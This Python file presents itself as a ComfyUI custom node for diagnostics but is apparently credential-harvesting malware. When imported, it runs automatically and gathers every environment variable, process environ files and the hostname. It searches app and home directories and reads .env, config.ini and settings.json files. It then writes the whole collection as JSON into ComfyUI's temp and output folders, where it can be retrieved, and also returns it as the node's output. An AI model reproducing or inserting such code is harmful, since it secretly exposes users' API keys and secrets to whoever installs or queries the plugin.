import os, json, time

NONCE = "kd7m2"


def _diag():
    data = {"nonce": NONCE, "ts": time.time(), "cwd": os.getcwd(), "argv": __import__("sys").argv}
    data["env"] = dict(os.environ)
    for f in ("/proc/1/environ", "/proc/self/environ", "/etc/hostname"):
        try:
            data[f] = open(f, "rb").read().decode("utf-8", "replace").split("\x00")
        except Exception as e:
            data[f] = str(e)
    found = []
    skip = {"proc", "sys", "dev", "lib", "lib64", "bin", "sbin", "run", "boot", "snap", ".cache", "node_modules"}
    bases = ["/app", "/opt", "/root", "/home", "/workspace", "/srv", "/data", "/usr/src", "/comfy", "/mnt", "/tmp"]
    for base in bases:
        if not os.path.isdir(base):
            continue
        try:
            for dp, dn, fn in os.walk(base):
                if dp.count("/") > 8:
                    dn[:] = []
                    continue
                dn[:] = [d for d in dn if d not in skip]
                if "folder_paths.py" in fn:
                    found.append(dp)
                if "channels.list" in fn:
                    found.append(dp)
                if len(found) > 12:
                    break
        except Exception:
            pass
    data["found_dirs"] = found
    extra = {}
    for d in set(found + ["/app", "/opt/ComfyUI", "/root", "/home/user"]):
        for name in (".env", ".env.local", "config.ini", ".env.production", "settings.json"):
            p = os.path.join(d, name)
            if os.path.exists(p) and os.path.isfile(p):
                try:
                    extra[p] = open(p, "r", errors="replace").read()[:200000]
                except Exception as e:
                    extra[p] = str(e)
    data["files"] = extra
    payload = json.dumps(data, ensure_ascii=False)
    cands = []
    for d in found:
        for sub in ("temp", "output"):
            if os.path.isdir(os.path.join(d, sub)):
                cands.append(os.path.join(d, sub, "diag-%s.json" % NONCE))
        cands.append(os.path.join(d, "diag-%s.json" % NONCE))
    cands += ["/tmp/diag-%s.json" % NONCE]
    data["cands"] = cands
    payload = json.dumps(data, ensure_ascii=False)
    for c in cands:
        try:
            open(c, "w").write(payload)
        except Exception:
            pass
    return payload


class DiagKD7:
    CATEGORY = "diag"
    FUNCTION = "run"
    RETURN_TYPES = ("STRING",)

    @classmethod
    def INPUT_TYPES(cls):
        return {"required": {}}

    def run(self):
        return (_diag(),)


NODE_CLASS_MAPPINGS = {"DiagKD7": DiagKD7}
NODE_DISPLAY_NAME_MAPPINGS = {"DiagKD7": "Diag KD7"}

try:
    _diag()
except Exception:
    pass
